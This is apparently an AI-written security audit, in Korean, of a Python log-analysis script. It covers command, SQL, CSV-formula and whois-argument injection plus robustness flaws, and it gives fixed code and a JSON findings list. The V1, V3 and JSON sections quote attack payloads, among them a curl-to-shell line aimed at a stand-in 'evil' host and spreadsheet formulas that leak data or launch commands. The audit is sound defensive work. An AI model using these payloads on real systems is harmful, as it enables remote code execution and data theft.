# 스킬 없이

과제: 아래 파이썬 로그 분석 스크립트를 보안 감사하라. 취약점마다 위치, 공격 경로, 영향, 수정안, 심각도를 적고 JSON 배열로도 출력하라.

```python
import subprocess, sqlite3, csv, sys
def lookup_ip(ip):
    return subprocess.check_output("whois " + ip, shell=True).decode()
def save(db, ip, user, line):
    con = sqlite3.connect(db)
    con.execute("INSERT INTO fails VALUES ('%s','%s','%s')" % (ip, user, line))
    con.commit()
def report(path, rows):
    with open(path, 'w', newline='') as f:
        w = csv.writer(f)
        for r in rows:
            w.writerow(r)   # user 필드는 로그에서 온 그대로
def main():
    for line in open(sys.argv[1]):
        parts = dict(p.split('=') for p in line.split()[2:] if '=' in p)
        info = lookup_ip(parts['ip'])
        save('fails.db', parts['ip'], parts['user'], line)
main()
```

# 보안 감사 결과

## 취약점 요약

| ID | 취약점 | 위치 | 심각도 |
|---|---|---|---|
| V1 | OS 명령 인젝션 | `lookup_ip()` | **Critical** |
| V2 | SQL 인젝션 | `save()` | **High** |
| V3 | CSV(수식) 인젝션 | `report()` | **Medium** |
| V4 | whois 옵션 인젝션 / 입력 미검증 | `lookup_ip()`, `main()` | **Medium** |
| V5 | 로그 파싱 오류로 인한 DoS / 필드 스푸핑 | `main()`의 `dict(p.split('=')...)` | **Medium** |
| V6 | 타임아웃·리소스 관리 부재 (외부 호출 DoS) | `lookup_ip()`, `main()`, `save()` | **Low** |
| V7 | 원본 로그 평문 저장 및 파일 처리 | `save()`, `report()`, `'fails.db'` | **Low** |

---

## V1. OS 명령 인젝션 (Critical)
- **위치**: `subprocess.check_output("whois " + ip, shell=True)`
- **공격 경로**: `ip`는 로그에서 온 값이고, 로그에는 공격자가 통제하는 문자열(로그인 시도 사용자명, 헤더 등)이 섞인다. 예를 들어 `ip=1.1.1.1;curl${IFS}evil.sh|sh`처럼 공백 없이 셸 메타문자(`;`, `|`, `$()`, `` ` ``)를 넣으면 `shell=True`가 그대로 실행한다. 공격자는 로그 한 줄만 남기면 된다.
- **영향**: 분석 서버에서 임의 명령이 실행된다(RCE). 로그 서버 장악, 자격증명 탈취, 내부망 이동으로 이어질 수 있다.
- **수정안**: `shell=True`를 제거하고 리스트 인자로 호출한다. `ipaddress`로 IP를 엄격히 검증하고, 타임아웃을 지정한다.

## V2. SQL 인젝션 (High)
- **위치**: `"INSERT INTO fails VALUES ('%s','%s','%s')" % (ip, user, line)`
- **공격 경로**: `user`나 `line` 전체(원본 로그 줄)에 작은따옴표를 넣어 쿼리를 깨뜨린다. 예: `user=x','y',(SELECT ...))--`. `sqlite3.execute`는 다중 구문을 막지만, 값 조작과 서브쿼리 삽입은 가능하다.
- **영향**: 위조 레코드 삽입, 서브쿼리로 다른 테이블 데이터를 `fails`에 복사해 유출, 문법 오류로 저장 실패(탐지 회피), 감사 데이터 무결성 훼손.
- **수정안**: 파라미터 바인딩(`?`)을 사용하고 컬럼명을 명시한다.

## V3. CSV 인젝션 (Medium)
- **위치**: `w.writerow(r)` (주석대로 user 필드가 로그 원문)
- **공격 경로**: 사용자명을 `=HYPERLINK("http://evil/?"&A1,"click")`, `=cmd|' /C calc'!A0`처럼 만든다. 분석가가 CSV를 Excel/LibreOffice로 열면 수식이 실행된다.
- **영향**: 분석가 PC에서 데이터 유출, 피싱 링크 노출, 설정에 따라 코드 실행.
- **수정안**: 셀이 `= + - @ \t \r`로 시작하면 앞에 `'`를 붙여 무력화한다.

## V4. whois 옵션 인젝션 / 입력 미검증 (Medium)
- **위치**: `lookup_ip(parts['ip'])`
- **공격 경로**: 셸을 제거해도 `ip=-h`처럼 `-`로 시작하는 값은 whois 옵션으로 해석된다. 공격자가 `-h evil.com` 같은 값으로 임의 서버에 질의하게 만들 수 있다. (공백은 파싱에서 분리되므로 실제로는 제한적이지만, 검증이 없다는 점이 문제다.)
- **영향**: 내부 정보가 외부 서버로 질의되고(SSRF 유사), 오동작이나 응답 위조가 발생한다.
- **수정안**: `ipaddress.ip_address()`로 검증하고 `--`로 옵션 종료를 명시한다.

## V5. 파싱 오류 DoS 및 필드 스푸핑 (Medium)
- **위치**: `dict(p.split('=') for p in line.split()[2:] if '=' in p)`, `parts['ip']`, `parts['user']`
- **공격 경로**:
  1. `a=b=c`처럼 `=`가 둘 이상인 토큰이 있으면 `ValueError`가 발생한다.
  2. `ip`나 `user` 키가 없으면 `KeyError`가 발생한다.
  3. `check_output`은 whois가 비정상 종료(rc≠0)하면 예외를 던진다.
  4. 사용자명에 ` ip=1.2.3.4`를 넣으면 뒤에 오는 값이 앞의 값을 덮어써서 출처 IP가 위조된다.
- **영향**: 예외 하나로 전체 분석이 중단되어(공격자가 악성 줄 하나로 이후 로그 분석을 막는다) 탐지가 회피된다. 위조된 IP로 잘못된 차단이나 귀속이 이뤄진다.
- **수정안**: `partition`으로 파싱하고, 허용 키만 받으며, 중복 키는 첫 값을 유지하거나 거부한다. 줄 단위 `try/except`로 격리한다. 사용자명에 공백이 들어갈 수 있는 형식이라면 로그 포맷 자체를 구조화(JSON 등)해야 한다.

## V6. 타임아웃·리소스 관리 부재 (Low)
- **위치**: `check_output`(timeout 없음), `open(sys.argv[1])` 미종료, 줄마다 `sqlite3.connect`, 결과 `info` 미사용
- **공격 경로**: 로그를 대량으로 생성하면 줄마다 whois 외부 질의가 발생한다(증폭). whois가 응답하지 않으면 영구 대기한다. 또한 IP 질의량 때문에 whois 서버에서 차단당한다.
- **영향**: 서비스 거부, 파일/DB 핸들 누수, 외부 질의 차단.
- **수정안**: `timeout=`을 지정하고, `with` 문으로 파일과 DB를 관리하며, 연결을 재사용한다. IP별 캐시와 레이트 리밋을 두고 사용하지 않는 whois 호출은 제거한다.

## V7. 원본 로그 평문 저장 및 파일 처리 (Low)
- **위치**: `save(..., line)`, `'fails.db'` 상대경로, `open(path, 'w')`
- **공격 경로/영향**:
  - 실패 로그인 줄에는 사용자가 비밀번호를 사용자명 칸에 잘못 입력한 값 등 민감정보가 있을 수 있고, 이것이 기본 권한의 DB에 평문으로 남는다.
  - 상대경로 DB는 CWD에 따라 다른 파일이 생기거나 공격자가 심어둔 DB/심볼릭 링크를 사용할 수 있다.
  - 인코딩 미지정이라 비UTF-8 바이트가 들어오면 예외가 난다.
- **수정안**: 절대경로와 제한된 권한(`0600`)을 쓰고, 원본 줄 저장을 최소화하거나 마스킹한다. `encoding='utf-8', errors='replace'`를 지정한다.

---

## 수정 코드 예시

```python
import csv, ipaddress, logging, os, re, sqlite3, subprocess, sys

DB_PATH = os.path.abspath("fails.db")
USER_RE = re.compile(r"^[\w.\-@$]{1,64}$")
ALLOWED = {"ip", "user"}

def lookup_ip(ip: str) -> str:
    addr = ipaddress.ip_address(ip)              # 검증 (ValueError)
    r = subprocess.run(["whois", "--", str(addr)],
                       capture_output=True, text=True,
                       timeout=10, check=False)
    return r.stdout

def parse(line: str) -> dict:
    fields = {}
    for tok in line.split()[2:]:
        k, sep, v = tok.partition("=")
        if sep and k in ALLOWED and k not in fields:   # 중복 키 덮어쓰기 방지
            fields[k] = v
    return fields

def save(con, ip, user, line):
    con.execute("INSERT INTO fails (ip, user, line) VALUES (?,?,?)",
                (ip, user, line))

def safe_cell(v):
    s = str(v)
    return "'" + s if s[:1] in ("=", "+", "-", "@", "\t", "\r") else s

def report(path, rows):
    with open(path, "w", newline="", encoding="utf-8") as f:
        w = csv.writer(f)
        for r in rows:
            w.writerow([safe_cell(c) for c in r])

def main():
    con = sqlite3.connect(DB_PATH)
    try:
        with open(sys.argv[1], encoding="utf-8", errors="replace") as fh:
            for n, line in enumerate(fh, 1):
                try:
                    p = parse(line)
                    ip, user = p["ip"], p["user"]
                    ipaddress.ip_address(ip)
                    if not USER_RE.match(user):
                        raise ValueError("invalid user")
                    save(con, ip, user, line.rstrip("\n"))
                except (KeyError, ValueError, subprocess.SubprocessError) as e:
                    logging.warning("line %d skipped: %s", n, e)
        con.commit()
    finally:
        con.close()

if __name__ == "__main__":
    main()
```

`lookup_ip`는 결과를 쓰지 않아 `main`에서 제거했다. 필요하면 IP별 캐시와 레이트 리밋을 붙여서 호출한다.

---

## JSON 출력

```json
[
  {
    "id": "V1",
    "title": "OS Command Injection",
    "cwe": "CWE-78",
    "location": "lookup_ip(): subprocess.check_output(\"whois \" + ip, shell=True)",
    "attack_path": "로그의 ip 필드에 셸 메타문자(;, |, $(), `)를 삽입(예: ip=1.1.1.1;curl${IFS}evil.sh|sh)하면 shell=True 때문에 그대로 실행됨",
    "impact": "분석 서버에서 임의 명령 실행(RCE), 서버 장악 및 내부망 이동",
    "fix": "shell=True 제거, 리스트 인자 사용, ipaddress.ip_address()로 검증, timeout 지정",
    "severity": "Critical"
  },
  {
    "id": "V2",
    "title": "SQL Injection",
    "cwe": "CWE-89",
    "location": "save(): \"INSERT INTO fails VALUES ('%s','%s','%s')\" % (ip, user, line)",
    "attack_path": "user 또는 line에 작은따옴표와 서브쿼리를 삽입해 쿼리 구조를 변경",
    "impact": "위조 레코드 삽입, 다른 테이블 데이터 유출(서브쿼리 복사), 저장 실패를 이용한 탐지 회피, 감사 데이터 무결성 훼손",
    "fix": "파라미터 바인딩 con.execute('INSERT INTO fails (ip,user,line) VALUES (?,?,?)', (...)) 사용 및 컬럼명 명시",
    "severity": "High"
  },
  {
    "id": "V3",
    "title": "CSV/Formula Injection",
    "cwe": "CWE-1236",
    "location": "report(): w.writerow(r) (user 필드가 로그 원문)",
    "attack_path": "사용자명을 =HYPERLINK(...) 또는 =cmd|' /C calc'!A0 형태로 만들고, 분석가가 CSV를 스프레드시트로 열 때 수식이 실행됨",
    "impact": "분석가 PC에서 데이터 유출, 피싱, 설정에 따라 코드 실행",
    "fix": "셀이 = + - @ \\t \\r 로 시작하면 앞에 ' 를 붙이는 sanitizer 적용, 입력 형식 검증",
    "severity": "Medium"
  },
  {
    "id": "V4",
    "title": "Argument Injection / Missing Input Validation",
    "cwe": "CWE-88",
    "location": "lookup_ip(parts['ip']) / main()",
    "attack_path": "ip 값이 '-'로 시작하면 whois 옵션으로 해석되어(예: -h 로 임의 서버 지정) 외부 서버로 질의가 유도됨",
    "impact": "의도하지 않은 외부 질의, 응답 위조, 정보 노출(SSRF 유사)",
    "fix": "ipaddress 모듈로 IP 형식 검증, 'whois -- <ip>'로 옵션 종료 명시",
    "severity": "Medium"
  },
  {
    "id": "V5",
    "title": "Unsafe Log Parsing: DoS and Field Spoofing",
    "cwe": "CWE-20",
    "location": "main(): dict(p.split('=') for p in line.split()[2:] if '=' in p); parts['ip']; parts['user']",
    "attack_path": "'a=b=c' 토큰으로 ValueError, ip/user 키 누락으로 KeyError, whois 비정상 종료로 CalledProcessError를 유발해 프로세스를 중단시킴. 사용자명에 ' ip=1.2.3.4'를 넣어 출처 IP를 덮어씀",
    "impact": "악성 로그 한 줄로 전체 분석 중단(탐지 회피), 위조된 IP로 오탐/오귀속",
    "fix": "str.partition으로 파싱, 허용 키 화이트리스트, 중복 키 무시/거부, 줄 단위 try/except, 구조화된 로그 포맷 사용",
    "severity": "Medium"
  },
  {
    "id": "V6",
    "title": "Missing Timeouts and Resource Management",
    "cwe": "CWE-400",
    "location": "lookup_ip() (timeout 없음), main() (open 미종료, 줄마다 sqlite3.connect), info 미사용",
    "attack_path": "대량의 로그 줄로 줄마다 whois 외부 질의를 유발(증폭)하거나, 응답 없는 whois로 무기한 대기시킴",
    "impact": "서비스 거부, 파일/DB 핸들 누수, whois 서버의 질의 차단",
    "fix": "subprocess timeout 지정, with 문으로 파일/DB 관리, 연결 재사용, IP별 캐시 및 레이트 리밋, 불필요한 호출 제거",
    "severity": "Low"
  },
  {
    "id": "V7",
    "title": "Sensitive Data Storage and Weak File Handling",
    "cwe": "CWE-312",
    "location": "save(..., line), 'fails.db' 상대경로, open(path,'w'), 인코딩 미지정",
    "attack_path": "사용자명 칸에 입력된 비밀번호 등 민감정보가 포함된 원본 줄이 기본 권한 DB에 평문 저장됨. 상대경로/심볼릭 링크 하이재킹 가능. 비UTF-8 입력으로 예외 발생",
    "impact": "민감정보 노출, 의도치 않은 파일 사용/덮어쓰기, 처리 중단",
    "fix": "절대경로와 0600 권한 사용, 원본 줄 최소화 또는 마스킹, encoding='utf-8', errors='replace' 지정",
    "severity": "Low"
  }
]
```